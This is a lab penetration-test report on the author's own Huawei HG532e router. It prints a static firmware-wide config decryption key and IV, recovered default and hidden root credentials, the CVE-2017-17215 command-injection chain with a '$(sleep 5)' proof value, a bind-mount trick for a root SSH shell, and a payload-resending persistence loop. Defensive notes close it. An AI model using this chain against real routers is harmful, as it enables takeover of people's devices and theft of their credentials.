# Technical report — Huawei HG532e (V100R001C176B011)

Authorized testing of the author's own router, isolated lab segment, 2026-11-27.

---

## 1. Scope and environment

The target is an HG532e ADSL router supplied by Algérie Télécom (DJAWEB). It was factory-reset and reconfigured during the engagement, which changed its behaviour mid-test:

- Before the reset it broadcast `DJAWEB_nointernet` (open); after the reset it broadcast `DJAWEB_74819` (WPA2-PSK).
- Port 37215 was closed in an early full-port scan and open later. The UPnP/TR-064 stack is not always started; do not trust a single scan.

Access path during testing:

```
operator host (Arch) --ssh--> lab host "box" (Debian, 192.168.1.78)
box --wifi DJAWEB_74819--> 192.168.1.2
box --> router LAN 192.168.1.1
```

A SOCKS5 proxy on the operator host (`ssh -D 1080 box`) provided a stable path to the router UI across network changes.

---

## 2. The config export

### 2.1 Obtaining it

The web UI exposes `downloadconfigfile.conf` from the management page. The resulting 18,576-byte file has 7.99 bits/byte entropy, all 256 byte values present, and a size that is a multiple of 16 — encrypted, not compressed.

### 2.2 Cracking the container

Attempts that failed first:

- The static key from the public `laanwj` gist, as AES-128/192/256 in ECB and CBC, zero IV and IV=key.
- 2,166 device-derived key candidates (serial, device ID, hardware/firmware version, batch, MAC, SSID, Wi-Fi key, admin password; raw/upper/lower/reversed; MD5/SHA1/SHA256; 16/24/32 bytes; zero/space/`0` padding) across 40,070 strict attempts.
- `clippit/huawei-hg` (implements the older byte-substitution cipher for other HG models, not this one).
- CTR/CFB/OFB, header-derived keys and repeating-XOR.

What worked:

```
cipher : AES-128-CBC
key    : 3E4F5612EF64305955D543B0AE350880
iv     : 8049E91025A6B54876C3B4868090D3FC
padding: none (zero padding, 2 trailing zero bytes)
layout : 128-byte raw header (RSA-1024 signature) + AES-128-CBC ciphertext
```

The first 128 bytes are a high-entropy header with no length/CRC/hash field — the RSA-1024 signature over the XML. It is not part of the CBC stream; the ciphertext begins at byte 128 and decrypts with the static IV. A second export is byte-identical, so there is no timestamp or nonce. Verified against the reference plaintext: 18,446 bytes, sha256 `57db5bf9…`.

### 2.3 Credentials recovered

| Account | Secret | Source |
|---|---|---|
| Web UI `admin` | `26D49F3AE9` | `X_Web/UserInfo` (SHA-256, unsalted) |
| Web UI `user` | `user` | `X_Web/UserInfo` (view-only) |
| CLI `!!Huawei` | `@HuaweiHgw` | `X_Cli/UserInfo`, Userlevel 0 |
| Wi-Fi `DJAWEB_74819` | `8319126293B4E` | WLAN PSK |
| WPS device password | `78172487` | WPS |
| PPPoE | `ppp` / `ppp` | WANPPPConnection |
| TR-069 | `hgw`/`hgw`, `acs`/`acs` | ManagementServer |
| TR-064 | `TR064ConfigPwd=admin` | TR-064 config |

`TelnetEnable=1` and `WanManagementEnable=1` are set in the export.

---

## 3. CVE-2017-17215 on this build

### 3.1 The 401 that sent us the wrong way

`POST /ctrlt/DeviceUpgrade_1` without credentials returns:

```
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Digest realm="HuaweiHomeGateway", nonce=...
```

Using the web admin credentials with `--digest` passes HTTP authentication, but the SOAP layer then answers `500` with a UPnP fault `errorCode 401` — "Invalid Action". Every public PoC shape produced the same result, including the `schemas-upnp-org` namespaces and the `DeviceUpgrade`/`WANPPPConnection` variants.

Two things were wrong: the service URN and the credential.

### 3.2 Finding the real service name

The firmware's `bin/upnp` and `etc/upnp/DevUpg.xml` disclose the real contract:

```
service : urn:www-huawei-com:service:DeviceUpgrade:1
action  : Upgrade
args    : NewDownloadURL, NewStatusURL
command : upg -g -U %s -t '1 Firmware Upgrade Image' -c upnp -r %s -d -b
```

### 3.3 The credential that works

The public PoC carries a hardcoded Digest header for `username=dslf-config`. Sent against this device it returns **HTTP 200 `UpgradeResponse`**, while the admin Digest does not. The device therefore authenticates the PoC's precomputed Digest (its nonce checking is not tied to the current challenge), and separately authorises the SOAP action.

### 3.4 Execution proof

```
baseline NewStatusURL=http://.../status        -> 200, 0.069 s
NewStatusURL=$(sleep 5)                        -> 200, 5.090 s
```

XML entities are unescaped before the shell sees them (`&amp;&amp;`, `&lt;`), so the command string can contain any shell syntax. `upg` never contacted the supplied `NewDownloadURL`, which means the wrapper's download step is not a usable channel — only the injected command runs.

The injection runs as **uid 0** (confirmed later through the shell).

### 3.5 Exec environment

The wrapper shell is minimal and hostile to classic tradecraft:

- `/bin/sh` (busybox/ash), `/bin/busybox`, `/bin/ping`, `cat`, `ls`, `mount`, `chmod` exist.
- No `nc`, `wget`, `httpd`, `telnetd`, `inetd`, `setsid`, `nohup`.
- Background children die when the wrapper shell exits; only binaries that daemonise themselves survive.
- The UPnP daemon is single-threaded: a foreground blocking command wedges `:37215` until reboot.

---

## 4. From blind exec to an interactive root shell

### 4.1 A surviving listener

`/bin/sshd -p 2222` daemonises and survives the wrapper shell. This is the first reliable listener.

### 4.2 The account that opens it

`!!Huawei` / `@HuaweiHgw` (from the decrypted config, Userlevel 0).

- Over **telnet** it fails. The ATP CLI's line reader strips `!`, so the username silently becomes `Huawei`, and the password is then rejected.
- Over **SSH** it works: the literal `!!Huawei` reaches the auth backend.

The account lands in the ATP CLI, not a shell. The CLI's command set is `cls`, `debug`, `help`, `save`, `?`, `exit`; `debug` has `display`, `set`, `trace` subcommands, and there is no `shell`/`exec`/`system`.

### 4.3 Turning the login shell into `/bin/sh`

`bin/sshd` hardcodes `/bin/cli` as the session binary. Replacing that path with a shell script turns the login into a shell:

```sh
#!/bin/sh
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
exec /bin/sh
```

Written to `/var/cli.sh`, then bind-mounted over `/bin/cli`.

Two gotchas, both discovered the hard way:

1. **`chmod 755` before the mount.** A 644 script makes `execv("/bin/cli")` fail and the login silently falls back to the ATP CLI (which prints the account record and exits).
2. **Mount and sshd in the same injection.** The payload must write, chmod, mount and start sshd in one request, so they share the mount namespace.

Verified result:

```
Uid: 0  0  0  0
Gid: 0  0  0  0
CapEff: 00000000fffffeff
Linux version 2.6.21.5 (yangjie@build.huawei.com) #3 Wed Apr 10 17:42:50 CST 2013
```

SSH client flags required by Dropbear 0.50:

```
-o KexAlgorithms=+diffie-hellman-group1-sha1
-o HostKeyAlgorithms=+ssh-rsa
-o PubkeyAcceptedAlgorithms=+ssh-rsa
-o Ciphers=+aes128-cbc,3des-cbc
-o MACs=+hmac-sha1
```

---

## 5. Persistence

Nothing on the device is writable and persistent: `/` is squashfs, `/var`, `/tmp`, `/mnt` are tmpfs, and the only persistent store is flash (`mtd3`), which holds the squashfs itself. The import path for configuration is RSA-signed, so config injection is out.

The implemented persistence is host-side:

- One atomic 37215 payload writes `/var/cli.sh`, chmods it, binds it over `/bin/cli`, and starts `sshd -p 2222`.
- A systemd timer on the LAN host runs a script every 60 s; if `2222` is closed it re-sends the payload. It also re-selects the router's Wi-Fi SSID if the host has roamed.

Tested with a real reboot: the shell returned in ~50 s, `Uid: 0 0 0 0`.

Firmware-level persistence would require replacing the squashfs in `mtd3`. That needs a **v3 big-endian** squashfs builder (modern `mksquashfs` writes v4, which this kernel cannot mount) and carries a brick risk; it was not attempted.

---

## 6. Root cause and impact

- The config export uses a **static, firmware-wide AES key/IV**. Anyone with the export can recover every credential.
- The UPnP/TR-064 service is reachable on the LAN, dispatches a firmware-upgrade action, and passes two user-controlled strings to `system()` without validation.
- The hidden `!!Huawei` superuser account exists with a fixed, well-known password; the only mitigating quirk is that the telnet CLI mangles the username.
- The SSH daemon accepts a legacy KEX and a hardcoded CLI path, which makes the bind-mount trick trivial once root exec exists.

Impact is full root on the device, credential disclosure, and — with a crafted payload — the ability to interfere with the firmware-upgrade path.

---

## 7. Defensive notes

- Do not expose 37215 to the WAN; disable TR-064/UPnP if not needed.
- Remove or rotate the hidden `!!Huawei` account; do not ship a fixed superuser password.
- Per-device key derivation for config export (and signed *and* encrypted storage).
- The firmware is EOL; the real fix is replacement.

---

## 8. Evidence index

| Artifact | Source |
|---|---|
| `artifacts/downloadconfigfile.conf` | export from the web UI |
| `artifacts/config_decrypted.xml` | decrypted with `tools/decrypt_config.py` |
| `artifacts/nmap-summary.txt` | port scan from the lab host |
| `artifacts/root-shell-proof.txt` | uid/kernel transcript |

Additional raw material (timing tables, HTTP exchanges, firmware dumps) is referenced in the engagement record and intentionally not committed here.
